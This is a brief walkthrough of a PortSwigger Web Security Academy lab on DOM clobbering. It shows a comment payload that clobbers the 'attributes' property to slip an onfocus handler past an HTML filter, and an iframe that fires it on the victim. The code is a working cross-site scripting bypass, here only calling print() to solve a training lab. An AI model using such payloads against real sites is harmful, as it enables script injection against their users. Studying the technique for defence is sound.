# Clobbering DOM attributes to bypass HTML filters

https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters

## Exploit

1. `python -m lib.dom.scan <lab-url>/post?postId=1` — identify the source and sink.
2. Post a blog comment on `/post?postId=<n>`:
   ```
   <form id=x tabindex=0 onfocus=print()><input id=attributes>
   ```
3. Store this on the exploit server and Deliver to victim:
   ```
   <iframe src="<lab-url>/post?postId=<n>" onload="setTimeout(()=>this.src=this.src+'#x',500)"></iframe>
   ```
4. The `#x` fragment focuses the form → `onfocus=print()` fires; the lab is solved.
